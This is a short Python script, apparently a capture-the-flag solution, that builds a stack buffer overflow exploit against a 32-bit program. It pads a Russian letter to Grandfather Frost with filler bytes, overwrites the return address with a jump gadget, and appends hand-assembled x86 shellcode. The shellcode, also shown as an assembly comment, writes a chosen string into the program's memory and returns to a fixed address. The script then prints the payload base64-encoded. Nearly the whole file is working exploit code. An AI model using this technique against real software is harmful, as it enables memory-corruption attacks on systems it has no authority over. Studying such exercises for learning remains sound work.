import base64
import struct

'''
mov esi, 0x08217000
mov ebx, [esi]
mov dword ptr [ebx + 0x00], 0xd0203031
mov dword ptr [ebx + 0x04], 0xd0b0d0b1
mov dword ptr [ebx + 0x08], 0xd0bbd0bb
mov dword ptr [ebx + 0x0c], 0x20b2d0be
mov dword ptr [ebx + 0x10], 0xbed0bfd0
mov dword ptr [ebx + 0x14], 0xd090d020
mov dword ptr [ebx + 0x18], 0xd09ed09a
mov dword ptr [ebx + 0x1c], 0x0083d1a1
lea edi, [esp + 0x14]
mov [edi], ebx
mov dword ptr [edi + 0x04], 31
mov dword ptr [edi + 0x08], 31
lea ebp, [esp + 0x1094]
mov esi, 0x08212000
mov ebx, esi
push 0x0804d38a
ret
'''

def w(x):
  return struct.pack('<I', x)

s = 0x08217000
j = 0x08060d09
q = 0x0804d38a
p = (
  b'\xbe' + w(s) +
  b'\x8b\x1e' +
  b'\xc7\x43\x00' + w(0xd0203031) +
  b'\xc7\x43\x04' + w(0xd0b0d0b1) +
  b'\xc7\x43\x08' + w(0xd0bbd0bb) +
  b'\xc7\x43\x0c' + w(0x20b2d0be) +
  b'\xc7\x43\x10' + w(0xbed0bfd0) +
  b'\xc7\x43\x14' + w(0xd090d020) +
  b'\xc7\x43\x18' + w(0xd09ed09a) +
  b'\xc7\x43\x1c' + w(0x0083d1a1) +
  b'\x8d\x7c\x24\x14' +
  b'\x89\x1f' +
  b'\xc7\x47\x04' + w(31) +
  b'\xc7\x47\x08' + w(31) +
  b'\x8d\xac\x24\x94\x10\x00\x00' +
  b'\xbe' + w(0x08212000) +
  b'\x89\xf3' +
  b'\x68' + w(q) +
  b'\xc3'
)

x = '''Дорогой Дедушка Мороз,
В этом году я вёл себя хорошо'''.encode()
x += b'\x00'
x += b'A' * (0x1030 - len(x))
x += w(0)
x += w(0)
x += w(0)
x += w(0)
x += w(j)
x += w(s)
x += p

print(base64.b64encode(x).decode())